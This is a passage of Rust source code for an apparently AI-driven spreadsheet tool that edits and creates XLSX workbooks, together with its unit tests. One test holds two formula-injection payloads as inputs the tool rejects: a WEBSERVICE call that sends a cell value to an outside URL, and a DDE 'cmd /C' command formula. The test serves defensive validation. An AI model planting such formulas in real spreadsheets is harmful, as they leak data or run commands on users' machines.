            let entry = Regex::new(
                r#"(?s)<(\w+:)?Override\b[^>]*calcChain[^>]*(?:/>|>.*?</(\w+:)?Override>)"#,
            )?;
            self.set(
                "[Content_Types].xml",
                entry.replace_all(&kinds, "").into_owned(),
            );
        }
        Ok(chain)
    }
}

/// Makes the changes in a workbook's bytes. The result is read back and compared with the original
/// before it is returned.
pub fn apply_changes(bytes: &[u8], changes: &[CellChange]) -> Result<Edited> {
    let before = read_stored(bytes)?;
    let names: Vec<String> = before.iter().map(|s| s.name.clone()).collect();
    let mut wanted: BTreeMap<formulas::Cell, &CellChange> = BTreeMap::new();
    for change in changes {
        let sheet = names
            .iter()
            .position(|n| *n == change.sheet)
            .with_context(|| format!("The sheet {} is gone", change.sheet))?;
        let at = formulas::parse_cell(&change.cell).context("Not a cell")?;
        let (now, now_text) = current(&before[sheet], at);
        if !same_input(&now, &change.old) {
            bail!(
                "{}!{} has changed since this edit was made: it is now {now_text}, not {}",
                change.sheet,
                change.cell,
                change.old_text
            );
        }
        wanted.insert((sheet, at), change);
    }

    let mut after = grids(&before);
    let mut stale = formulas::untrusted_results(&names, &after);
    stale.extend(wanted.keys());
    for (&(sheet, (row, column)), change) in &wanted {
        let (value, formula) = match &change.new {
            CellInput::Empty => (Value::Empty, None),
            CellInput::Number(n) | CellInput::Date(n) => (Value::Number(*n), None),
            CellInput::Text(_) | CellInput::Bool(_) => (Value::Text, None),
            CellInput::Formula(formula) => (Value::Unknown, Some(formula.clone())),
        };
        after[sheet]
            .entry(row)
            .or_default()
            .insert(column, Entry { value, formula });
    }
    let results = formulas::recalculate(&names, &mut after, &stale);

    let mut archive = zip::ZipArchive::new(Cursor::new(bytes))?;
    let mut package = Package::open(&mut archive)?;
    let mut styles = match package.styles.clone() {
        Some(name) => Some((name.clone(), Styles::parse(part(&mut archive, &name)?)?)),
        None => None,
    };
    let touched: BTreeSet<usize> = wanted
        .keys()
        .chain(results.keys())
        .map(|cell| cell.0)
        .collect();
    for sheet in touched {
        let path = package
            .sheets
            .iter()
            .find(|(name, _)| *name == names[sheet])
            .map(|(_, path)| path.clone())
            .with_context(|| format!("Could not find the sheet {} in the file", names[sheet]))?;
        let xml = part(&mut archive, &path)?;
        let parsed = parse_sheet(&xml)?;
        let mut writes: BTreeMap<Position, CellWrite> = BTreeMap::new();
        for (&(s, at), change) in wanted.range((sheet, (0, 0))..(sheet + 1, (0, 0))) {
            debug_assert_eq!(s, sheet);
            let place = format!("{}!{}", change.sheet, change.cell);
            if package.base_1904 && matches!(change.new, CellInput::Date(_)) {
                bail!("This workbook counts dates from 1904, which Keel cannot write. Change the date in Excel.");
            }
            if parsed.protected {
                bail!(
                    "The sheet {} is protected. Remove the protection in Excel first.",
                    change.sheet
                );
            }
            let covered = parsed.merged.iter().find(|(rows, columns)| {
                (rows.0..=rows.1).contains(&at.0)
                    && (columns.0..=columns.1).contains(&at.1)
                    && at != (rows.0, columns.0)
            });
            if let Some((rows, columns)) = covered {
                bail!(
                    "{place} is hidden under a merged cell. Change {}{} instead.",
                    column_name(columns.0),
                    rows.0 + 1
                );
            }
            let find = |row: usize| {
                let row = parsed.rows.iter().find(|r| r.number == row + 1)?;
                row.cells.iter().find(|c| c.column == at.1)
            };
            let old = find(at.0);
            if old.is_some_and(|cell| cell.shared) {
                bail!("{place} holds a formula that other cells use too. Change it in Excel.");
            }
            // A new cell looks like the one above it, as when typing below a table in Excel.
            let mut style = old
                .or_else(|| find(at.0.checked_sub(1)?))
                .and_then(|cell| get(&cell.attributes, "s"))
                .and_then(|s| s.parse().ok());
            if let (CellInput::Date(_), Some((_, styles))) = (&change.new, &mut styles) {
                style = styles.date_format(style)?;
            }
            writes.insert(at, CellWrite::Set(&change.new, style));
        }
        let xml = if writes.is_empty() {
            xml
        } else {
            rewrite_sheet(&xml, &parsed, &writes)
        };
        // New formulas are in the file now, so their results can be stored like the others.
        let parsed = parse_sheet(&xml)?;
        let stored: BTreeMap<Position, CellWrite> = results
            .range((sheet, (0, 0))..(sheet + 1, (0, 0)))
            .map(|(&(_, at), &value)| (at, CellWrite::Result(value)))
            .collect();
        let xml = rewrite_sheet(&xml, &parsed, &stored);
        package.set(&path, xml);
    }
    if let Some((name, styles)) = styles.filter(|(_, styles)| styles.changed) {
        package.set(&name, styles.xml);
    }
    let removed = package.ask_for_calculation(&mut archive)?;

    let bytes = save(&mut archive, &package, &removed)?;
    let after = read_stored(&bytes).context("The changed workbook could not be read back")?;
    verify(&before, &after, &wanted, &results)?;
    Ok(Edited {
        bytes,
        note: results_note(&names, &results),
    })
}

/// Excel refuses a whole file for one prefix that is not declared. The reader does not mind.
fn ensure_prefixes_known(xml: &str) -> Result<()> {
    use quick_xml::name::ResolveResult;
    let mut reader = quick_xml::NsReader::from_str(xml);
    loop {
        match reader.read_event()? {
            Event::Start(tag) | Event::Empty(tag) => {
                let mut found = vec![reader.resolve_element(tag.name()).0];
                for attribute in tag.attributes() {
                    found.push(reader.resolve_attribute(attribute?.key).0);
                }
                for result in found {
                    if let ResolveResult::Unknown(prefix) = result {
                        bail!("The prefix {} is unknown", String::from_utf8_lossy(&prefix));
                    }
                }
            }
            Event::Eof => return Ok(()),
            _ => {}
        }
    }
}

/// The file with the changed parts. All others are copied as they are.
pub(crate) fn save(
    archive: &mut zip::ZipArchive<Cursor<&[u8]>>,
    package: &Package,
    removed: &[String],
) -> Result<Vec<u8>> {
    for name in &package.changed {
        ensure_prefixes_known(&package.parts[name]).with_context(|| {
            format!("Keel could not write {name} correctly, so nothing was saved")
        })?;
    }
    let mut writer = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let mut new = package.changed.clone();
    for index in 0..archive.len() {
        let file = archive.by_index_raw(index)?;
        let name = file.name().to_string();
        new.remove(&name);
        if removed.contains(&name) {
            continue;
        }
        if package.changed.contains(&name) {
            drop(file);
            writer.start_file(&name, zip::write::SimpleFileOptions::default())?;
            writer.write_all(package.parts[&name].as_bytes())?;
        } else {
            writer.raw_copy_file(file)?;
        }
    }
    for name in new {
        writer.start_file(&name, zip::write::SimpleFileOptions::default())?;
        writer.write_all(package.parts[&name].as_bytes())?;
    }
    Ok(writer.finish()?.into_inner())
}

fn same_input(a: &CellInput, b: &CellInput) -> bool {
    let number = |input: &CellInput| match input {
        CellInput::Number(n) | CellInput::Date(n) => Some(*n),
        _ => None,
    };
    let text = |input: &CellInput| match input {
        CellInput::Bool(b) => Some(if *b { "TRUE" } else { "FALSE" }.to_string()),
        CellInput::Text(text) => Some(text.trim().to_string()),
        _ => None,
    };
    match (number(a), number(b)) {
        (Some(a), Some(b)) => number_text(a) == number_text(b),
        _ => a == b || (text(a).is_some() && text(a) == text(b)),
    }
}

/// The new file must hold the changes, and nothing else may differ.
fn verify(
    before: &[Sheet],
    after: &[Sheet],
    wanted: &BTreeMap<formulas::Cell, &CellChange>,
    results: &BTreeMap<formulas::Cell, Option<f64>>,
) -> Result<()> {
    let cells = |sheets: &[Sheet]| -> BTreeMap<formulas::Cell, (String, Option<String>)> {
        sheets
            .iter()
            .enumerate()
            .flat_map(|(index, sheet)| {
                sheet.rows.iter().flat_map(move |row| {
                    row.cells.iter().map(move |cell| {
                        let at = (index, (row.number - 1, cell.column));
                        (at, (cell.text.clone(), cell.formula.clone()))
                    })
                })
            })
            .filter(|(at, _)| !wanted.contains_key(at) && !results.contains_key(at))
            .collect()
    };
    let names = |sheets: &[Sheet]| sheets.iter().map(|s| s.name.clone()).collect::<Vec<_>>();
    let made = wanted.iter().all(|(&(sheet, at), change)| {
        matches!(change.new, CellInput::Date(_))
            || same_input(&current(&after[sheet], at).0, &change.new)
    });
    if names(before) != names(after) || cells(before) != cells(after) || !made {
        bail!("Keel could not change this workbook without risk to its other contents, so nothing was saved");
    }
    Ok(())
}

fn results_note(names: &[String], results: &BTreeMap<formulas::Cell, Option<f64>>) -> String {
    let known: Vec<String> = results
        .iter()
        .filter_map(|(&(sheet, (row, column)), value)| {
            let place = format!("{}!{}{}", names[sheet], column_name(column), row + 1);
            Some(format!("{place} = {}", number_text((*value)?)))
        })
        .collect();
    let mut note = String::new();
    if !known.is_empty() {
        let more = known.len().saturating_sub(LISTED_RESULTS);
        note = format!("Recalculated: {}", known[..known.len() - more].join(", "));
        if more > 0 {
            note.push_str(&format!(" and {more} more"));
        }
        note.push('.');
    }
    let unknown = results.len() - known.len();
    if unknown > 0 {
        note.push_str(&format!(
            "{}{unknown} formula cell{} will show a value when Excel opens the file.",
            if note.is_empty() { "" } else { " " },
            if unknown == 1 { "" } else { "s" }
        ));
    }
    note
}

// ---------------------------------------------------------------------------------------------
// New workbooks

/// The sheets in CSV text. A line `## Sheet: Name` starts another sheet.
fn sheet_texts(content: &str) -> Vec<(String, String)> {
    let content = content.strip_prefix('\u{feff}').unwrap_or(content);
    let mut parts: Vec<(String, String)> = Vec::new();
    for line in content.split_inclusive('\n') {
        if let Some(name) = line.strip_prefix(SHEET_HEADING) {
            parts.push((name.trim().to_string(), String::new()));
        } else if let Some((_, text)) = parts.last_mut() {
            text.push_str(line);
        } else if !line.trim().is_empty() {
            parts.push(("Sheet1".to_string(), line.to_string()));
        }
    }
    parts
}

/// Refuses CSV text where a comma inside a sentence or a number split one cell into several.
/// Such a file opens without an error, with the ends of the sentences in unnamed columns.
pub fn ensure_cells_not_split(content: &str) -> Result<()> {
    for (_, text) in sheet_texts(content) {
        let (table, delimiter) = csv_table(&text);
        let mut reader = csv::ReaderBuilder::new()
            .has_headers(false)
            .flexible(true)
            .delimiter(delimiter)
            .from_reader(table.as_bytes());
        let mut columns = None;
        let mut split = 0;
        let mut unquoted = Vec::new();
        for record in reader.records() {
            let record = record?;
            let cells: Vec<&str> = record.iter().collect();
            let columns = *columns.get_or_insert(cells.len());
            let used = cells.iter().rposition(|c| !c.trim().is_empty());
            if used.is_some_and(|last| last >= columns)
                && (cells.windows(2).any(|pair| continues(pair[0], pair[1]))
                    || has_split_formula(&cells))
            {
                split += 1;
                unquoted.extend(split_cells(&cells, char::from(delimiter)));
            }
        }
        if let (Some(columns), true) = (columns, split > 0) {
            let mark = char::from(delimiter);
            // Name the cells, ready to copy. A whole row, printed without its
            // quotes, made a model resend cells it had already fixed.
            unquoted.truncate(10);
            bail!(
                "Nothing was created. {split} row{} more cells than the {columns} columns of the first row, because a cell has {mark} inside its text and no double quotes around it. Write these cells with the quotes, exactly like this, and send the full content again:\n{}",
                if split == 1 { " has" } else { "s have" },
                unquoted.join("\n"),
            );
        }
    }
    Ok(())
}

/// Whether `left` starts an unquoted formula whose parentheses were split across a delimiter.
fn has_open_formula_paren(left: &str) -> bool {
    let trimmed = left.trim_start();
    if !trimmed.starts_with('=') {
        return false;
    }
    let mut depth = 0isize;
    let mut in_quotes = false;
    for ch in trimmed.chars() {
        if ch == '"' {
            in_quotes = !in_quotes;
        } else if !in_quotes {
            if ch == '(' {
                depth += 1;
            } else if ch == ')' {
                depth -= 1;
            }
        }
    }
    depth > 0
}

fn has_split_formula(cells: &[&str]) -> bool {
    cells.iter().any(|cell| has_open_formula_paren(cell))
}

/// The cells of a row that were cut at `mark`, put back together and quoted.
fn split_cells(cells: &[&str], mark: char) -> Vec<String> {
    let mut whole: Vec<(String, bool)> = Vec::new();
    for (i, cell) in cells.iter().enumerate() {
        match whole.last_mut() {
            Some((text, cut)) if continues(cells[i - 1], cell) || has_open_formula_paren(text) => {
                text.push(mark);
                text.push_str(cell);
                *cut = true;
            }
            _ => whole.push((cell.to_string(), false)),
        }
    }
    let quoted = |text: String| format!("\"{}\"", text.replace('"', "\"\""));
    whole
        .into_iter()
        .filter_map(|(text, cut)| cut.then(|| quoted(text)))
        .collect()
}

/// Whether `right` reads as the rest of `left`: "events" + " approvals", or "1" + "850.00".
fn continues(left: &str, right: &str) -> bool {
    let digits = right.bytes().take_while(u8::is_ascii_digit).count();
    let thousands = left.trim_start_matches(['-', '$', '€', '£']);
    (right.starts_with(' ') && !right.trim().is_empty())
        || (digits == 3
            && right.as_bytes().get(3) == Some(&b'.')
            && (1..=3).contains(&thousands.len())
            && thousands.bytes().all(|b| b.is_ascii_digit()))
}

/// Makes a workbook from CSV text. A line `## Sheet: Name` starts another sheet.
pub fn create_workbook(content: &str) -> Result<Edited> {
    let parts = sheet_texts(content);
    let mut book = rust_xlsxwriter::Workbook::new();
    let mut later = Vec::new();
    let mut filled = false;
    for (name, text) in &parts {
        let rows = parse_rows(text).with_context(|| format!("Cannot make the sheet {name}"))?;
        filled |= !rows.is_empty();
        let sheet = book
            .add_worksheet()
            .set_name(name)
            .with_context(|| format!("Excel does not accept {name} as a sheet name"))?;
        later.extend(write_rows(sheet, name, &rows)?);
    }
    if !filled {
        bail!("An Excel file needs rows. Write the content as CSV, with one line for each row.");
    }
    let bytes = book.save_to_buffer()?;
    if later.is_empty() {
        return Ok(Edited {
            bytes,
            note: String::new(),
        });
    }
    apply_changes(&bytes, &later)
}

pub(crate) fn parse_rows(text: &str) -> Result<Vec<Vec<CellInput>>> {
    let delimiter = csv_table(text).1;
    let mut reader = csv::ReaderBuilder::new()
        .has_headers(false)
        .flexible(true)
        .delimiter(delimiter)
        .from_reader(text.as_bytes());
    let mut rows = Vec::new();
    for record in reader.records() {
        let record = record?;
        // In comma-separated text a comma inside a number is a thousands mark.
        let row: Result<Vec<_>> = record
            .iter()
            .map(|cell| parse_text(cell, delimiter != b','))
            .collect();
        rows.push(row?);
    }
    Ok(rows)
}

/// Writes the values and returns the formulas, which are added once the values are in place.
fn write_rows(
    sheet: &mut rust_xlsxwriter::Worksheet,
    name: &str,
    rows: &[Vec<CellInput>],
) -> Result<Vec<CellChange>> {
    use rust_xlsxwriter::Format;
    let widest = rows.iter().map(Vec::len).max().unwrap_or(0);
    let header = rows
        .iter()
        .position(|row| {
            row.len() * 2 > widest
                && row
                    .iter()
                    .all(|cell| matches!(cell, CellInput::Text(_) | CellInput::Empty))
        })
        .filter(|&index| index + 1 < rows.len());
    let mut formulas = Vec::new();
    for column in 0..widest {
        let cells = || rows.iter().filter_map(|row| row.get(column));
        let decimals = cells().any(|c| matches!(c, CellInput::Number(n) if n.fract() != 0.0));
        let format = |row: usize, cell: &CellInput| {
            let mut format = Format::new();
            if Some(row) == header {
                format = format.set_bold();
            }
            match cell {
                CellInput::Date(_) => format.set_num_format_index(14),
                // Format 4 is "1 850,00" in the reader's own style.
                CellInput::Number(_) | CellInput::Formula(_) if decimals => {
                    format.set_num_format_index(4)
                }
                _ => format,
            }
        };
        for (index, row) in rows.iter().enumerate() {
            let Some(cell) = row.get(column) else {
                continue;
            };
            let (at_row, at_column) = (u32::try_from(index)?, u16::try_from(column)?);
            let format = format(index, cell);
            match cell {
                CellInput::Empty => continue,
                CellInput::Number(n) | CellInput::Date(n) => {
                    sheet.write_number_with_format(at_row, at_column, *n, &format)?
                }
                CellInput::Text(text) => {
                    sheet.write_string_with_format(at_row, at_column, text, &format)?
                }
                CellInput::Bool(b) => {
                    sheet.write_boolean_with_format(at_row, at_column, *b, &format)?
                }
                CellInput::Formula(formula) => {
                    formulas.push(CellChange {
                        sheet: name.to_string(),
                        cell: format!("{}{}", column_name(column), index + 1),
                        old: CellInput::Empty,
                        new: CellInput::Formula(formula.clone()),
                        old_text: String::new(),
                        new_text: format!("={formula}"),
                    });
                    sheet.write_blank(at_row, at_column, &format)?
                }
            };
        }
    }
    if let Some(header) = header {
        sheet.set_freeze_panes(u32::try_from(header)? + 1, 0)?;
    }
    sheet.autofit();
    Ok(formulas)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::spreadsheets::{read_workbook, tests::expenses, to_text};
    use serde_json::json;

    fn edit(bytes: &[u8], changes: serde_json::Value) -> Result<(Edited, Vec<CellChange>)> {
        let changes = parse_changes(&read_workbook(bytes)?, &changes)?;
        Ok((apply_changes(bytes, &changes)?, changes))
    }

    fn parts(bytes: &[u8]) -> BTreeMap<String, Vec<u8>> {
        let mut archive = zip::ZipArchive::new(Cursor::new(bytes)).unwrap();
        (0..archive.len())
            .map(|i| {
                let mut file = archive.by_index(i).unwrap();
                let mut data = Vec::new();
                file.read_to_end(&mut data).unwrap();
                (file.name().to_string(), data)
            })
            .collect()
    }

    #[test]
    fn a_new_table_with_split_sentences_is_refused() {
        let error = ensure_cells_not_split(
            "Version,Area,What it does\nv0.5.0,Chat,Web search.\nv0.6.0,Code,Streaming events, approvals, and sessions.\n",
        )
        .unwrap_err()
        .to_string();
        assert!(
            error.contains("1 row has more cells than the 3 columns"),
            "{error}"
        );
        assert!(
            error.ends_with("\n\"Streaming events, approvals, and sessions.\""),
            "{error}"
        );

        for split in [
            "Item,Price\nDesk,1,850.00\n",
            "Nimi;Kuvaus\nPöytä;Tammi; öljytty\n",
            "## Sheet: A\na,b\n1,2\n## Sheet: B\na,b\nx,one, two\n",
        ] {
            assert!(ensure_cells_not_split(split).is_err(), "{split}");
        }
        for fine in [
            "Version,What it does\nv0.6.0,\"Events, approvals, and sessions.\"\n",
            "a, b, c\n1, 2, 3\n",
            "Budget 2026\nItem,Jan,Feb\nRent,900,900\n",
            "Item,Total\nRent,900,,\n",
            "Company,Oy\nItem,Jan,Feb\nRent,900,900\n",
            "Nimi;Hinta\nPöytä;1 850,00\n",
            "Just one column\nwith text\n",
            "",
        ] {
            ensure_cells_not_split(fine).unwrap();
        }
    }

    /// From a real run: the model had quoted one cell, was shown the row without
    /// those quotes, and sent the same table until the job was stopped.
    #[test]
    fn the_refusal_names_only_the_cells_that_still_need_quotes() {
        let error = ensure_cells_not_split(
            "Version,Change,Who\nv1,\"Reads, changes and saves.\",People in Work, such as \"Oy\", and others\nv2,\"Quoted, so fine\",Everyone\n",
        )
        .unwrap_err()
        .to_string();
        let cells: Vec<&str> = error.lines().skip(1).collect();
        assert_eq!(
            cells,
            ["\"People in Work, such as \"\"Oy\"\", and others\""],
            "{error}"
        );
    }

    #[test]
    fn changes_cells_and_the_totals_that_use_them() {
        let book = expenses();
        let (edited, changes) = edit(
            &book,
            json!([
                {"cell": "Kulut!C6", "value": "1 052,10"},
                {"cell": "kulut!B6", "value": "Neste & <Pojat>"},
                {"cell": "Kulut!A7", "value": "31.1.2027"},
                {"cell": "Kulut!D7", "value": "00999"},
                {"cell": "'Budjetti Q1'!B3", "value": "=B2+Kulut!C8"},
            ]),
        )
        .unwrap();
        let text = to_text(&read_workbook(&edited.bytes).unwrap());
        for line in [
            "row 6: 2027-01-21 | Neste & <Pojat> | 1052.1 | 00200 | 104.2",
            "row 7: 2027-01-31 | Clas Ohlson | 9 | 00999 | 18",
            "row 8:  | Yhteensä | 1100",
            "row 3:  | 2600",
        ] {
            assert!(text.contains(line), "missing {line} in\n{text}");
        }
        assert_eq!(
            edited.note,
            "Recalculated: Kulut!C8 = 1100, Budjetti Q1!B3 = 2600."
        );
        // Everything but the two sheets is untouched.
        let (old, new) = (parts(&book), parts(&edited.bytes));
        let differs: Vec<&str> = old
            .iter()
            .filter(|(name, data)| new.get(*name) != Some(data))
            .map(|(name, _)| name.as_str())
            .collect();
        assert_eq!(
            differs,
            ["xl/worksheets/sheet1.xml", "xl/worksheets/sheet2.xml"]
        );

        let undone = apply_changes(&edited.bytes, &reversed(&changes)).unwrap();
        assert_eq!(
            to_text(&read_workbook(&undone.bytes).unwrap()),
            to_text(&read_workbook(&book).unwrap())
        );
    }

    #[test]
    fn new_rows_look_like_the_row_above() {
        let (edited, _) = edit(
            &expenses(),
            json!([
                {"cell": "Kulut!A8", "value": "2027-02-01"},
                {"cell": "Kulut!C10", "value": 5},
                {"cell": "Kulut!H3", "value": "2027-02-02"},
            ]),
        )
        .unwrap();
        let sheet = &read_workbook(&edited.bytes).unwrap()[0];
        let shown: Vec<(usize, &str)> = sheet
            .rows
            .iter()
            .flat_map(|row| {
                row.cells
                    .iter()
                    .map(|cell| (row.number, cell.text.as_str()))
            })
            .collect();
        for cell in [(8, "2027-02-01"), (10, "5"), (3, "2027-02-02")] {
            assert!(shown.contains(&cell), "{shown:?}");
        }
        let xml =
            String::from_utf8(parts(&edited.bytes)["xl/worksheets/sheet1.xml"].clone()).unwrap();
        let style = |cell: &str| {
            let tag = xml.split(&format!("r=\"{cell}\"")).nth(1).unwrap();
            tag.split('>').next().unwrap().to_string()
        };
        assert_eq!(style("A8"), style("A7"), "{xml}");
    }

    #[test]
    fn a_formula_only_excel_knows_is_not_left_with_its_old_value() {
        let mut book = rust_xlsxwriter::Workbook::new();
        let sheet = book.add_worksheet();
        sheet.write(0, 0, 3).unwrap();
        let formula = rust_xlsxwriter::Formula::new("=IF(A1>2,1,0)").set_result("1");
        sheet.write(1, 0, formula).unwrap();
        let (edited, _) = edit(
            &book.save_to_buffer().unwrap(),
            json!([{"cell": "A1", "value": 1}]),
        )
        .unwrap();
        let text = to_text(&read_workbook(&edited.bytes).unwrap());
        assert!(text.contains("row 2: (not calculated)"), "{text}");
        assert!(
            edited.note.contains("1 formula cell will show"),
            "{}",
            edited.note
        );
        let workbook = String::from_utf8(parts(&edited.bytes)["xl/workbook.xml"].clone()).unwrap();
        assert_eq!(
            workbook.matches("fullCalcOnLoad=\"1\"").count(),
            1,
            "{workbook}"
        );
    }

    #[test]
    fn refuses_what_it_cannot_do_safely() {
        let mut book = rust_xlsxwriter::Workbook::new();
        let plain = rust_xlsxwriter::Format::new();
        book.add_worksheet()
            .set_name("A")
            .unwrap()
            .merge_range(0, 0, 0, 2, "Otsikko", &plain)
            .unwrap();
        book.add_worksheet()
            .set_name("B")
            .unwrap()
            .write(0, 0, 1)
            .unwrap()
            .protect();
        let book = book.save_to_buffer().unwrap();
        for (cell, value, reason) in [
            ("A!B1", json!(1), "Change A1 instead"),
            ("B!A1", json!(1), "protected"),
            ("C!A1", json!(1), "The sheets are: A, B"),
            ("A1", json!(1), "Name the sheet too"),
            ("A!A1:B2", json!(1), "not one cell"),
            ("A!A5", json!("1,850"), "two numbers"),
            ("A!A5", json!("=SUMMA(A1;A2)"), "English"),
            ("A!A5", json!("=WEBSERVICE(\"http://x\"&A1)"), "not allowed"),
            ("A!A5", json!("=cmd|' /C calc'!A0"), "not allowed"),
        ] {
            let error = edit(&book, json!([{"cell": cell, "value": value}]))
                .err()
                .unwrap_or_else(|| panic!("{cell} {value} was accepted"));
            assert!(format!("{error:#}").contains(reason), "{error:#}");
        }
        let mut old = parse_changes(
            &read_workbook(&book).unwrap(),
            &json!([{"cell": "A!A1", "value": "Uusi"}]),
        )
        .unwrap();
        old[0].old = CellInput::Text("Toinen".into());
        let error = apply_changes(&book, &old).err().unwrap().to_string();
        assert!(error.contains("has changed since"), "{error}");
    }

    #[test]
    fn makes_a_workbook_from_csv() {
        let made = create_workbook(
            "## Sheet: Karhut\nAsiakas;Viite;Eräpäivä;Summa\n\
             Nurmi Oy;0012345;15.12.2026;1 850,50\n\
             Kahvila;12345678901234567890;2026-12-04;412,35\n\
             Yhteensä;;;=SUM(D2:D3)\n## Sheet: Muut\na,b\n\"1,850\",2\n",
        )
        .unwrap();
        let text = to_text(&read_workbook(&made.bytes).unwrap());
        for line in [
            "row 2: Nurmi Oy | 0012345 | 2026-12-15 | 1850.5",
            "row 3: Kahvila | 12345678901234567890 | 2026-12-04 | 412.35",
            "row 4: Yhteensä |  |  | 2262.85",
            "Formulas: D4 =SUM(D2:D3)",
            "row 2: 1,850 | 2",
        ] {
            assert!(text.contains(line), "missing {line} in\n{text}");
        }
        assert!(create_workbook("  \n").is_err());
    }

    #[test]
    fn part_strips_utf8_bom_and_add_format_handles_shrinking_count() {
        // 1. UTF-8 BOM in styles/sheet XML must be stripped by `part()`.
        let mut cursor = Cursor::new(Vec::new());
        {
            let mut zip = zip::ZipWriter::new(&mut cursor);
            zip.start_file("xl/styles.xml", zip::write::SimpleFileOptions::default())
                .unwrap();
            std::io::Write::write_all(&mut zip, "\u{feff}<styleSheet/>".as_bytes()).unwrap();
            zip.finish().unwrap();
        }
        let raw = cursor.into_inner();
        let mut archive = zip::ZipArchive::new(Cursor::new(raw.as_slice())).unwrap();
        assert_eq!(
            part(&mut archive, "xl/styles.xml").unwrap(),
            "<styleSheet/>"
        );

        // 2. Stale cellXfs count="100" shrinking to "2" must not underflow.
        let stale_styles =
            r#"<styleSheet><cellXfs count="100"><xf numFmtId="0"/></cellXfs></styleSheet>"#;
        let mut styles = Styles::parse(stale_styles.to_string()).unwrap();
        let added = styles.date_format(Some(0)).unwrap();
        assert_eq!(added, Some(1));
        assert!(styles.xml.contains(r#"count="2""#), "{}", styles.xml);
    }

    #[test]
    fn preserves_unrelated_if_formula_cache_and_bool_type_across_edit_and_undo() {
        let mut book = rust_xlsxwriter::Workbook::new();
        let s1 = book.add_worksheet();
        s1.set_name("Expenses").unwrap();
        s1.write(0, 0, 10).unwrap();
        s1.write_boolean(1, 0, true).unwrap();
        let s2 = book.add_worksheet();
        s2.set_name("Summary").unwrap();
        s2.write(0, 0, 150).unwrap();
        let f = rust_xlsxwriter::Formula::new("=IF(A1>100,\"High\",\"Low\")").set_result("High");
        s2.write(1, 0, f).unwrap();
        let raw = book.save_to_buffer().unwrap();

        let (edited, changes) = edit(
            &raw,
            json!([
                {"cell": "Expenses!A1", "value": 25},
                {"cell": "Expenses!A2", "value": false},
            ]),
        )
        .unwrap();
        let summary_text = to_text(&read_workbook(&edited.bytes).unwrap());
        assert!(summary_text.contains("High"), "{summary_text}");

        let undone = apply_changes(&edited.bytes, &reversed(&changes)).unwrap();
        let sheet1_xml =
            String::from_utf8(parts(&undone.bytes)["xl/worksheets/sheet1.xml"].clone()).unwrap();
        assert!(sheet1_xml.contains("t=\"b\""), "{sheet1_xml}");
        let undone_text = to_text(&read_workbook(&undone.bytes).unwrap());
        assert!(undone_text.contains("High"), "{undone_text}");
    }

    #[test]
    fn rejects_unquoted_csv_formula_with_commas_and_accepts_quoted() {
        let err = ensure_cells_not_split("Item,Price,Rounded\nDesk,100,=ROUND(B2*0.255,2)\n")
            .unwrap_err()
            .to_string();
        assert!(err.contains("double quotes"), "{err}");
        assert!(err.contains("\"=ROUND(B2*0.255,2)\""), "{err}");
        assert!(
            ensure_cells_not_split("Item,Price,Rounded\nDesk,100,\"=ROUND(B2*0.255,2)\"\n").is_ok()
        );
    }

    #[test]
    fn ask_for_calculation_cleans_paired_calc_chain_tags() {
        let mut cursor = Cursor::new(Vec::new());
        {
            let mut zip = zip::ZipWriter::new(&mut cursor);
            let opts = zip::write::SimpleFileOptions::default();
            zip.start_file("_rels/.rels", opts).unwrap();
            zip.write_all(br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>"#).unwrap();
            zip.start_file("xl/workbook.xml", opts).unwrap();
            zip.write_all(br#"<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>"#).unwrap();
            zip.start_file("xl/_rels/workbook.xml.rels", opts).unwrap();
            zip.write_all(br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"></Relationship><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/calcChain" Target="calcChain.xml"></Relationship></Relationships>"#).unwrap();
            zip.start_file("[Content_Types].xml", opts).unwrap();
            zip.write_all(br#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/xl/calcChain.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.calcChain+xml"></Override></Types>"#).unwrap();
            zip.start_file("xl/calcChain.xml", opts).unwrap();
            zip.write_all(b"<calcChain/>").unwrap();
            zip.finish().unwrap();
        }
        let raw = cursor.into_inner();
        let mut archive = zip::ZipArchive::new(Cursor::new(raw.as_slice())).unwrap();
        let mut pkg = Package::open(&mut archive).unwrap();
        let removed = pkg.ask_for_calculation(&mut archive).unwrap();
        assert_eq!(removed, vec!["xl/calcChain.xml"]);
        assert!(!pkg.parts["xl/_rels/workbook.xml.rels"].contains("calcChain"));
        assert!(!pkg.parts["[Content_Types].xml"].contains("calcChain"));
    }

    #[test]
    fn preserves_formula_cell_with_empty_string_cached_value() {
        let mut cursor = Cursor::new(Vec::new());
        {
            let mut zip = zip::ZipWriter::new(&mut cursor);
            let opts = zip::write::SimpleFileOptions::default();
            zip.start_file("[Content_Types].xml", opts).unwrap();
            zip.write_all(br#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>"#).unwrap();
            zip.start_file("_rels/.rels", opts).unwrap();
            zip.write_all(br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>"#).unwrap();
            zip.start_file("xl/workbook.xml", opts).unwrap();
            zip.write_all(br#"<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>"#).unwrap();
